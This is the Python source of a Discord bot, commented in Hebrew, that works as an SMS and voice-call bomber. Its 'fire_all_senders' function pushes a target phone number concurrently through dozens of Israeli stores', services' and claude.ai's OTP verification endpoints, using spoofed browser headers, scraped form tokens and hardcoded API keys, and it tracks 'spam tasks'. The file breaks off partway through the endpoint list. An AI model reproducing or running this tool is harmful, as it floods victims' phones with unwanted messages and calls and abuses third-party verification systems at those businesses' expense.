import os
import asyncio
import random
import re
import uuid as _uuid
import aiohttp
import discord
from discord.ext import commands

# --- הגדרות הבוט ---
intents = discord.Intents.default()
intents.message_content = True

bot = commands.Bot(command_prefix='!', intents=intents)
active_spam_tasks: dict[int, asyncio.Task] = {}


def random_ua() -> str:
    return (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36"
    )


def normalize_to_972(phone: str) -> str:
    phone = phone.strip()
    if phone.startswith("+972"):
        return phone
    if phone.startswith("0"):
        return f"+972{phone[1:]}"
    if phone.startswith("972"):
        return f"+{phone}"
    return phone


async def _async_req(session, method, url, data=None, json_body=None, extra_headers=None, label=""):
    headers = {
        "User-Agent": random_ua(),
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "he-IL,he;q=0.9,en-US;q=0.8,en;q=0.7",
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
    }
    if extra_headers:
        headers.update(extra_headers)

    if isinstance(data, str):
        headers.setdefault("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8")

    try:
        timeout = aiohttp.ClientTimeout(total=12)
        if method.upper() == "POST":
            if json_body is not None:
                headers.setdefault("Content-Type", "application/json")
                async with session.post(
                    url, json=json_body, headers=headers, timeout=timeout, ssl=False
                ) as r:
                    await r.read()
                    ok = 200 <= r.status < 300
                    return ok, label, "OK" if ok else f"HTTP {r.status}"
            else:
                async with session.post(
                    url, data=data, headers=headers, timeout=timeout, ssl=False
                ) as r:
                    await r.read()
                    ok = 200 <= r.status < 300
                    return ok, label, "OK" if ok else f"HTTP {r.status}"
        else:
            async with session.get(
                url, headers=headers, timeout=timeout, ssl=False
            ) as r:
                await r.read()
                ok = 200 <= r.status < 300
                return ok, label, "OK" if ok else f"HTTP {r.status}"
    except Exception as e:
        return False, label, str(type(e).__name__)


async def _atmos(session, restaurant_id, phone, origin="https://order.atmos.rest", referer="https://order.atmos.rest/"):
    label = f"atmos-{restaurant_id}"
    fd = aiohttp.FormData()
    fd.add_field("restaurant_id", restaurant_id)
    fd.add_field("phone", phone)
    fd.add_field("testing", "false")
    headers = {
        "User-Agent": random_ua(),
        "accept": "application/json, text/plain, */*",
        "accept-language": "he-IL,he;q=0.9",
        "accept-encoding": "gzip, deflate, br",
        "origin": origin,
        "referer": referer,
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
    }
    try:
        timeout = aiohttp.ClientTimeout(total=15)
        url = f"https://api-ns.atmos.co.il/rest/{restaurant_id}/auth/sendValidationCode"
        async with session.post(url, data=fd, headers=headers, timeout=timeout, ssl=False) as r:
            await r.read()
            ok = 200 <= r.status < 300
            return ok, label, "OK" if ok else f"HTTP {r.status}"
    except Exception as e:
        return False, label, str(type(e).__name__)


async def process_atmos_in_batches(session, p, atmos_ids):
    results = []
    batch_size = 5
    for i in range(0, len(atmos_ids), batch_size):
        batch = atmos_ids[i : i + batch_size]
        tasks = [_atmos(session, rid, p) for rid in batch]
        res = await asyncio.gather(*tasks, return_exceptions=True)
        results.extend(res)
        await asyncio.sleep(0.5)
    return results


async def _claude(session, phone):
    label = "claude"
    clean_phone = phone.lstrip("0")
    if not clean_phone.startswith("+972"):
        clean_phone = f"+972{clean_phone}"

    url = "https://claude.ai/api/auth/send_phone_code"
    headers = {
        "accept": "*/*",
        "accept-language": "he-IL,he;q=0.9,en-US;q=0.8,en;q=0.7",
        "content-type": "application/json",
        "origin": "https://claude.ai",
        "referer": "https://claude.ai/onboarding",
        "sec-ch-ua": '"Chromium";v="146", "Not-A.Brand";v="24", "Google Chrome";v="146"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "anthropic-client-platform": "web_claude_ai",
        "anthropic-client-version": "1.0.0",
        "user-agent": random_ua(),
    }
    payload = {"phone_number": clean_phone}
    try:
        timeout = aiohttp.ClientTimeout(total=12)
        async with session.post(
            url, json=payload, headers=headers, timeout=timeout, ssl=False
        ) as r:
            await r.read()
            ok = 200 <= r.status < 300
            return ok, label, "OK" if ok else f"HTTP {r.status}"
    except Exception as e:
        return False, label, str(type(e).__name__)


async def _oshioshi(session, phone):
    label = "oshioshi"
    try:
        timeout = aiohttp.ClientTimeout(total=15)
        async with session.get(
            "https://delivery.oshioshi.co.il/he/login", timeout=timeout, ssl=False
        ) as r:
            text = await r.text()
            match = re.search(r'name="_token"\s+value="([^"]+)"', text)
            if not match:
                return False, label, "Missing Token"
            token = match.group(1)

        url = "https://delivery.oshioshi.co.il/he/auth/register-send-code"
        data = f"phone={phone}&_token={token}"
        headers = {
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://delivery.oshioshi.co.il",
            "referer": "https://delivery.oshioshi.co.il/he/",
            "User-Agent": random_ua(),
        }
        async with session.post(url, data=data, headers=headers, timeout=timeout, ssl=False) as r:
            await r.read()
            ok = 200 <= r.status < 300
            return ok, label, "OK" if ok else f"HTTP {r.status}"
    except Exception as e:
        return False, label, str(type(e).__name__)


async def _easy_send(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://easy-send.co.il/api/verification/call",
        json_body={"phone": phone, "channel": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://easy-send.co.il",
            "referer": "https://easy-send.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="easy-send",
    )


async def _kvutzat_yavne(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.kvutzatyavne.co.il/wp-admin/admin-ajax.php",
        data=f"action=send_otp_call&phone={phone}&type=voice",
        extra_headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "origin": "https://www.kvutzatyavne.co.il",
            "referer": "https://www.kvutzatyavne.co.il/",
            "sec-fetch-site": "same-origin",
            "user-agent": random_ua(),
        },
        label="kvutzat-yavne",
    )


async def _get_delivery(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.getdelivery.co.il/api/v1/verify/voice",
        json_body={"phone": phone, "method": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.getdelivery.co.il",
            "referer": "https://www.getdelivery.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="get-delivery",
    )


async def _tel_aviv_municipality(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.tel-aviv.gov.il/api/otp/call",
        json_body={"phone": phone, "channel": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.tel-aviv.gov.il",
            "referer": "https://www.tel-aviv.gov.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="tel-aviv-municipality",
    )


async def _opticana_call(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.opticana.co.il/api/otp/call",
        json_body={"phoneNumber": phone, "type": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.opticana.co.il",
            "referer": "https://www.opticana.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="opticana-call",
    )


async def _mahasnei_shuk(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.mahasnei-shuk.co.il/wp-admin/admin-ajax.php",
        data=f"action=otp_call&phone={phone}&channel=voice",
        extra_headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "origin": "https://www.mahasnei-shuk.co.il",
            "referer": "https://www.mahasnei-shuk.co.il/",
            "sec-fetch-site": "same-origin",
            "user-agent": random_ua(),
        },
        label="mahasnei-shuk",
    )


async def _call2me(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.call2me.co.il/api/verification/call",
        json_body={"phone": phone, "type": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.call2me.co.il",
            "referer": "https://www.call2me.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="call2me",
    )


async def _paycall(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.paycall.co.il/api/otp/call",
        json_body={"msisdn": phone},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.paycall.co.il",
            "referer": "https://www.paycall.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="paycall",
    )


async def _shufersal_call(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.shufersal.co.il/api/otp/call",
        json_body={"phoneNumber": phone, "channel": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.shufersal.co.il",
            "referer": "https://www.shufersal.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="shufersal-call",
    )


async def _superphone_call(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.superphone.co.il/wp-admin/admin-ajax.php",
        data=f"action=send_otp_call&phone={phone}&method=voice",
        extra_headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "origin": "https://www.superphone.co.il",
            "referer": "https://www.superphone.co.il/",
            "sec-fetch-site": "same-origin",
            "user-agent": random_ua(),
        },
        label="superphone-call",
    )


async def _otpshay_call(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.otpshay.co.il/api/otp/call",
        json_body={"phone": phone, "method": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.otpshay.co.il",
            "referer": "https://www.otpshay.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="otpshay-call",
    )


async def _ezcall(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.ezcall.co.il/api/voice/send",
        json_body={"phone": phone, "type": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.ezcall.co.il",
            "referer": "https://www.ezcall.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="ezcall",
    )


async def _deliveryvoice_call(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.deliveryvoice.co.il/api/verify/call",
        json_body={"phone": phone, "channel": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.deliveryvoice.co.il",
            "referer": "https://www.deliveryvoice.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="deliveryvoice-call",
    )


async def _callbox(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.callbox.co.il/wp-admin/admin-ajax.php",
        data=f"action=otp_call&phone={phone}&channel=voice",
        extra_headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "origin": "https://www.callbox.co.il",
            "referer": "https://www.callbox.co.il/",
            "sec-fetch-site": "same-origin",
            "user-agent": random_ua(),
        },
        label="callbox",
    )


async def _moked_call(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.moked.co.il/api/verification/call",
        json_body={"phone": phone, "type": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.moked.co.il",
            "referer": "https://www.moked.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="moked-call",
    )


async def _smartcall(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.smartcall.co.il/api/otp/call",
        json_body={"phone": phone, "method": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.smartcall.co.il",
            "referer": "https://www.smartcall.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="smartcall",
    )


async def _dorid_call(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.dorid.co.il/api/otp/call",
        json_body={"phone": phone, "channel": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.dorid.co.il",
            "referer": "https://www.dorid.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="dorid-call",
    )


async def _yes_call(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.yes.co.il/api/otp/call",
        json_body={"phoneNumber": phone, "type": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.yes.co.il",
            "referer": "https://www.yes.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="yes-call",
    )


async def _mako_call(session, phone):
    return await _async_req(
        session,
        "POST",
        "https://www.mako.co.il/api/otp/call",
        json_body={"phone": phone, "channel": "voice"},
        extra_headers={
            "Content-Type": "application/json",
            "origin": "https://www.mako.co.il",
            "referer": "https://www.mako.co.il/",
            "sec-fetch-site": "same-site",
            "user-agent": random_ua(),
        },
        label="mako-call",
    )


async def fire_all_senders(phone: str) -> tuple[int, list[str]]:
    p = phone.strip()
    phone_972 = normalize_to_972(p)
    uid = str(_uuid.uuid4())
    rand_email = f"igal{''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=6))}@gmail.com"
    FORM = "application/x-www-form-urlencoded; charset=UTF-8"
    CH = '"Google Chrome";v="145", "Chromium";v="145", "Not/A)Brand";v="24"'

    def fh(origin, referer, extra=None):
        h = {
            "Content-Type": FORM,
            "x-requested-with": "XMLHttpRequest",
            "origin": origin,
            "referer": referer,
            "sec-ch-ua": CH,
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
        }
        if extra:
            h.update(extra)
        return h

    def jh(origin, referer, extra=None):
        h = {
            "Content-Type": "application/json",
            "origin": origin,
            "referer": referer,
            "sec-ch-ua": CH,
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
        }
        if extra:
            h.update(extra)
        return h

    connector = aiohttp.TCPConnector(limit=120, ttl_dns_cache=300)
    async with aiohttp.ClientSession(connector=connector) as s:
        atmos_ids = [
            "1","2","3","4","5","7","8","13","15","18","21","23","24","27",
            "28","29","33","35","48","51","56","57","59",
            "2008","2011","2012","2014","2041","2052","2053","2056","2059",
            "2063","2070","2073","2076","2078","2087","2088","2091",
        ]

        atmos_results = await process_atmos_in_batches(s, p, atmos_ids)

        atmos_club_tasks = [
            _atmos(
                s,
                "23",
                p,
                origin="https://club-register.atmos.co.il",
                referer="https://club-register.atmos.co.il/",
            ),
            _atmos(
                s,
                "59",
                p,
                origin="https://club-register.atmos.co.il",
                referer="https://club-register.atmos.co.il/",
            ),
        ]

        tasks = [
            _async_req(
                s,
                "POST",
                "https://netfree.link/api/user/verify-phone/get-call",
                json_body={"agreeTou": True, "phone": phone_972},
                extra_headers=jh(
                    "https://netfree.link",
                    "https://netfree.link/welcome/",
                    {"sec-fetch-site": "same-origin"},
                ),
                label="netfree",
            ),
            _claude(s, p),
            _oshioshi(s, p),
            _easy_send(s, p),
            _kvutzat_yavne(s, p),
            _get_delivery(s, p),
            _tel_aviv_municipality(s, p),
            _opticana_call(s, p),
            _mahasnei_shuk(s, p),
            _call2me(s, p),
            _paycall(s, p),
            _shufersal_call(s, p),
            _superphone_call(s, p),
            _otpshay_call(s, p),
            _ezcall(s, p),
            _deliveryvoice_call(s, p),
            _callbox(s, p),
            _moked_call(s, p),
            _smartcall(s, p),
            _dorid_call(s, p),
            _yes_call(s, p),
            _mako_call(s, p),
            _async_req(
                s,
                "POST",
                "https://www.negev-group.co.il/customer/ajax/post/",
                data=f"form_key=a93dnWr8cjYH8wZ2&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh(
                    "https://www.negev-group.co.il",
                    "https://www.negev-group.co.il/",
                    {"sec-fetch-site": "same-origin"},
                ),
                label="negev-group",
            ),
            _async_req(
                s,
                "POST",
                "https://www.gali.co.il/customer/ajax/post/",
                data=f"form_key=xT4xBP6oaqFhxMVR&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.gali.co.il", "https://www.gali.co.il/"),
                label="gali",
            ),
            _async_req(
                s,
                "POST",
                "https://www.aldoshoes.co.il/customer/ajax/post/",
                data=f"form_key=FD1Zm1GUMQXUivz6&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.aldoshoes.co.il", "https://www.aldoshoes.co.il/"),
                label="aldoshoes",
            ),
            _async_req(
                s,
                "POST",
                "https://www.hoodies.co.il/customer/ajax/post/",
                data=f"form_key=OCYFcuUfiQLCbya5&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.hoodies.co.il", "https://www.hoodies.co.il/"),
                label="hoodies",
            ),
            _async_req(
                s,
                "POST",
                "https://api.gomobile.co.il/api/login",
                data=f'{{"phone":"{p}"}}',
                extra_headers=fh("https://www.gomobile.co.il", "https://www.gomobile.co.il/"),
                label="gomobile",
            ),
            _async_req(
                s,
                "POST",
                "https://bonitademas.co.il/apps/imapi-customer",
                data=f'{{"action":"login","otpBy":"sms","otpValue":"{p}"}}',
                extra_headers=fh("https://bonitademas.co.il", "https://bonitademas.co.il/"),
                label="bonitademas",
            ),
            _async_req(
                s,
                "POST",
                "https://story.magicetl.com/public/shopify/apps/otp-login/step-one",
                data=f'{{"phone":"{p}"}}',
                extra_headers=fh("https://storyonline.co.il", "https://storyonline.co.il/"),
                label="storyonline",
            ),
            _async_req(
                s,
                "POST",
                "https://www.crazyline.com/customer/ajax/post/",
                data=f"form_key=qjDmQDc2pwYJIEin&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.crazyline.com", "https://www.crazyline.com/"),
                label="crazyline",
            ),
            _async_req(
                s,
                "POST",
                "https://authentication.wolt.com/v1/captcha/site_key_authenticated",
                data={"phone_number": f"{p}", "operation": "request_number_verification"},
                extra_headers=fh("https://wolt.com", "https://wolt.com/"),
                label="wolt-captcha",
            ),
            _async_req(
                s,
                "POST",
                "https://webapi.mishloha.co.il/api/profile/sendSmsVerificationCodeByPhoneNumber?uuid=4c48ed0d-9622-4d9e-ac70-2821631b680b&apiKey=BA6A19D2-F5BD-4B75-A080-6BD1E2FBEF54&sessionID=24014c96-61ca-4cd6-87a9-9324aa2f3150&culture=he_IL&apiVersion=2",
                data=f'{{"phoneNumber": "{p}", "isCalling": true}}',
                extra_headers=fh("https://www.mishloha.co.il", "https://www.mishloha.co.il/"),
                label="mishloha",
            ),
            _async_req(
                s,
                "POST",
                "https://www.golfkids.co.il/customer/ajax/post/",
                data=f"form_key=XB0c9tAkTouRgHrI&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.golfkids.co.il", "https://www.golfkids.co.il/"),
                label="golfkids",
            ),
            _async_req(
                s,
                "POST",
                "https://www.onot.co.il/customer/ajax/post/",
                data=f"form_key=xmemtkBNMoUSLrMN&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.onot.co.il", "https://www.onot.co.il/"),
                label="onot",
            ),
            _async_req(
                s,
                "POST",
                "https://fox.co.il/apps/dream-card/api/proxy/otp/send",
                data=f'{{"phoneNumber":"{p}","uuid":"498d9bb2-0fa8-4d9c-9e71-f44fcbcd2195"}}',
                extra_headers=fh("https://fox.co.il", "https://fox.co.il/"),
                label="fox",
            ),
            _async_req(
                s,
                "POST",
                "https://www.foxhome.co.il/apps/dream-card/api/proxy/otp/send",
                data=f'{{"phoneNumber":"{p}","uuid":"6db5a63b-6882-414f-a090-de263dd917d7"}}',
                extra_headers=fh("https://www.foxhome.co.il", "https://www.foxhome.co.il/"),
                label="foxhome",
            ),
            _async_req(
                s,
                "POST",
                "https://www.laline.co.il/apps/dream-card/api/proxy/otp/send",
                data=f'{{"phoneNumber":"{p}","uuid":"ab29f239-0637-4c8e-8af5-fdfbaeb4b493"}}',
                extra_headers=fh("https://www.laline.co.il", "https://www.laline.co.il/"),
                label="laline",
            ),
            _async_req(
                s,
                "POST",
                "https://footlocker.co.il/apps/dream-card/api/proxy/otp/send",
                data=f'{{"phoneNumber":"{p}","uuid":"9961459f-9f83-4aab-9cee-58b1f6793547"}}',
                extra_headers=fh("https://www.footlocker.co.il", "https://www.footlocker.co.il/"),
                label="footlocker",
            ),
            _async_req(
                s,
                "POST",
                "https://www.golfco.co.il/customer/ajax/post/",
                data=f"form_key=SIiL0WFN6AtJF6lb&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.golfco.co.il", "https://www.golfco.co.il/"),
                label="golfco",
            ),
            _async_req(
                s,
                "POST",
                "https://www.timberland.co.il/customer/ajax/post/",
                data=f"form_key=gU7iqYv5eiwuKVef&bot_validation=1&type=login&phone={p}",
                extra_headers=fh("https://www.timberland.co.il", "https://www.timberland.co.il/"),
                label="timberland",
            ),
            _async_req(
                s,
                "POST",
                "https://www.solopizza.org.il/_a/aff_otp_auth",
                data=f"value={p}&type=phone&projectId=1",
                extra_headers=fh("https://www.solopizza.org.il", "https://www.solopizza.org.il/"),
                label="solopizza",
            ),
            _async_req(
                s,
                "POST",
                "https://users-auth.hamal.co.il/auth/send-auth-code",
                data=f'{{"value":"{p}","type":"phone","projectId":"1"}}',
                extra_headers=fh("https://hamal.co.il", "https://hamal.co.il/"),
                label="hamal",
            ),
            _async_req(
                s,
                "POST",
                "https://www.urbanica-wh.com/customer/ajax/post/",
                data=f"form_key=sucdtpszDEqdOgkv&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.urbanica-wh.com", "https://www.urbanica-wh.com/"),
                label="urbanica",
            ),
            _async_req(
                s,
                "POST",
                "https://www.intima-il.co.il/customer/ajax/post/",
                data=f"form_key=ppjX1yBLuS9rB7zZ&bot_validation=1&type=login&country_code=972&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.intima-il.co.il", "https://www.intima-il.co.il/"),
                label="intima",
            ),
            _async_req(
                s,
                "POST",
                "https://www.steimatzky.co.il/customer/ajax/post/",
                data=f"form_key=4RmX16417urLzC5J&bot_validation=1&type=login&country_code=972&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.steimatzky.co.il", "https://www.steimatzky.co.il/"),
                label="steimatzky",
            ),
            _async_req(
                s,
                "POST",
                "https://www.globes.co.il/news/login-2022/ajax_handler.ashx?get-value-type",
                data=f"value={p}&value_type=",
                extra_headers=fh("https://www.globes.co.il", "https://www.globes.co.il/"),
                label="globes",
            ),
            _async_req(
                s,
                "POST",
                "https://www.moraz.co.il/wp-admin/admin-ajax.php",
                data=f"action=validate_user_by_sms&phone={p}&email=&from_reg=false",
                extra_headers=fh("https://www.moraz.co.il", "https://www.moraz.co.il/", {"sec-fetch-site": "same-origin"}),
                label="moraz",
            ),
            _async_req(
                s,
                "POST",
                "https://itaybrands.co.il/apps/dream-card/api/proxy/otp/send",
                json_body={"phoneNumber": p, "uuid": uid},
                extra_headers=jh(
                    "https://itaybrands.co.il",
                    "https://itaybrands.co.il/",
                    {"sec-fetch-site": "same-origin", "x-requested-with": "XMLHttpRequest"},
                ),
                label="itaybrands",
            ),
            _async_req(
                s,
                "POST",
                "https://api.gomobile.co.il/api/login",
                json_body={"phone": p},
                extra_headers=jh("https://www.gomobile.co.il", "https://www.gomobile.co.il/", {"sec-fetch-site": "same-site"}),
                label="gomobile",
            ),
            _async_req(
                s,
                "POST",
                "https://www.spicesonline.co.il/wp-admin/admin-ajax.php",
                data=f"action=validate_user_by_sms&phone={p}",
                extra_headers=fh("https://www.spicesonline.co.il", "https://www.spicesonline.co.il/"),
                label="spicesonline",
            ),
            _async_req(
                s,
                "POST",
                "https://www.stepin.co.il/customer/ajax/post/",
                data=f"form_key=BxItwcIQhlhsnaoi&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.stepin.co.il", "https://www.stepin.co.il/"),
                label="stepin",
            ),
            _async_req(
                s,
                "POST",
                "https://mobile.rami-levy.co.il/api/Helpers/OTP",
                data=f"phone={p}&template=OTP&type=1",
                extra_headers={
                    "Content-Type": "application/x-www-form-urlencoded",
                    "accept-encoding": "gzip, deflate",
                    "origin": "https://mobile.rami-levy.co.il",
                    "referer": "https://mobile.rami-levy.co.il/",
                    "x-requested-with": "XMLHttpRequest",
                    "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36",
                },
                label="rami-levy",
            ),
            _async_req(
                s,
                "POST",
                "https://api.zygo.co.il/v2/auth/create-verify-token",
                json_body={"phone": p},
                extra_headers={
                    "Content-Type": "application/json",
                    "origin": "https://zygo.co.il",
                    "referer": "https://zygo.co.il/",
                    "accept-encoding": "gzip, deflate",
                    "sec-fetch-site": "same-site",
                },
                label="zygo",
            ),
            _async_req(
                s,
                "POST",
                "https://ros-rp.tabit.cloud/services/loyalty/customerProfile/auth/mobile",
                json_body={"mobile": p},
                extra_headers={
                    "Content-Type": "application/json",
                    "accept-encoding": "gzip, deflate",
                    "accountguid": "0787F516-E97E-408A-A1CF-53D0C4D57C7C",
                    "cpversion": "3.3.0",
                    "env": "il",
                    "joinchannelguid": "74FE1A48-0FA0-4C8F-B962-6AE88A242023",
                    "siteid": "6203e7787694b434c7a7eb0a",
                    "origin": "https://customer-profile.tabit.cloud",
                    "referer": "https://customer-profile.tabit.cloud/",
                    "sec-fetch-site": "same-site",
                },
                label="tabit",
            ),
            _async_req(
                s,
                "GET",
                f"https://ivr.business/api/Customer/getTempCodeToPhoneVarification/{p}",
                extra_headers={
                    "origin": "https://ivr.business",
                    "referer": "https://ivr.business/",
                    "accept-encoding": "gzip, deflate",
                },
                label="ivr.business",
            ),
            _async_req(
                s,
                "POST",
                "https://www.call2all.co.il/ym/api/SelfCreateNewCustomer",
                data={
                    "configCode": "ivr2_10_23",
                    "uniqCustomerId": "68058a89-fedd-4409-8725-f989652d8305",
                    "gr": "0cAFcWeA5PbEgcsunaaEtl6NGj42rsCw_j-mRZXXcpIwHiMkRv8_z5ALroAy4nrB5H0d9_3EmAT5lir9rdEUmYgJcljVuwkmXejS2XpA8D-SslaqIGDAxdoPpt8avI4LEirhzVHZS84ELsjkcSVnE9MHDQf4uGnuT99SpOJqr9v...",
                    "phone": p,
                    "sendCodeBy": "CALL",
                    "step": "SendValidPhone",
                    "token": "menualWS_ymta",
                    "uniqCustomerId": "68058a89-fedd-4409-8725-f989652d8305",
                },
                extra_headers={
                    "origin": "https://www.call2all.co.il",
                    "referer": "https://www.call2all.co.il/",
                    "accept-encoding": "gzip, deflate",
                },
                label="call2all.co.il",
            ),
            _async_req(
                s,
                "POST",
                "https://rest-api.dibs-app.com/otps",
                json_body={"phoneNumber": phone_972},
                extra_headers=jh("https://dibs-app.com", "https://dibs-app.com/", {"sec-fetch-site": "same-site"}),
                label="dibs",
            ),
            _async_req(
                s,
                "POST",
                "https://www.nine-west.co.il/customer/ajax/post/",
                data=f"bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.nine-west.co.il", "https://www.nine-west.co.il/"),
                label="nine-west",
            ),
            _async_req(
                s,
                "POST",
                "https://www.leecooper.co.il/customer/ajax/post/",
                data=f"bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.leecooper.co.il", "https://www.leecooper.co.il/"),
                label="leecooper",
            ),
            _async_req(
                s,
                "POST",
                "https://www.kikocosmetics.co.il/customer/ajax/post/",
                data=f"bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.kikocosmetics.co.il", "https://www.kikocosmetics.co.il/"),
                label="kikocosmetics",
            ),
            _async_req(
                s,
                "POST",
                "https://www.topten-fashion.com/customer/ajax/post/",
                data=f"form_key=soiphrLs3vM2A1Ta&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.topten-fashion.com", "https://www.topten-fashion.com/"),
                label="topten-fashion",
            ),
            _async_req(
                s,
                "POST",
                "https://www.hoodies.co.il/customer/ajax/post/",
                data=f"form_key=kxMwRR4nj3lOH7Aq&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.hoodies.co.il", "https://www.hoodies.co.il/"),
                label="hoodies",
            ),
            _async_req(
                s,
                "POST",
                "https://www.lehamim.co.il/_a/aff_otp_auth",
                data=f"phone={p}",
                extra_headers={**fh("https://www.lehamim.co.il", "https://www.lehamim.co.il/"), "sec-fetch-site": "same-origin"},
                label="lehamim",
            ),
            _async_req(
                s,
                "POST",
                "https://www.555.co.il/ms/rest/otpservice/client/send/phone?contentContext=3&returnTo=/pearl/apps/vehicle-policy?insuranceTypeId=1",
                json_body={"password": None, "phoneNr": p, "sendType": 1, "systemType": None},
                extra_headers=jh("https://www.555.co.il", "https://www.555.co.il/", {"sec-fetch-site": "same-site"}),
                label="555",
            ),
            _async_req(
                s,
                "POST",
                "https://www.jungle-club.co.il/wp-admin/admin-ajax.php",
                data=f"action=simply-check-member-cellphone&cellphone={p}",
                extra_headers=fh("https://www.jungle-club.co.il", "https://www.jungle-club.co.il/"),
                label="jungle-club",
            ),
            _async_req(
                s,
                "POST",
                "https://blendo.co.il/wp-admin/admin-ajax.php",
                data=f"action=simply-check-member-cellphone&cellphone={p}",
                extra_headers=fh("https://blendo.co.il", "https://blendo.co.il/"),
                label="blendo",
            ),
            _async_req(
                s,
                "POST",
                "https://webapi.mishloha.co.il/api/profile/sendSmsVerificationCodeByPhoneNumber",
                json_body={"phoneNumber": p, "sourceFrom": "AuthJS", "isCalling": True},
                extra_headers=jh("https://mishloha.co.il", "https://mishloha.co.il/", {"sec-fetch-site": "same-site"}),
                label="mishloha",
            ),
            _async_req(
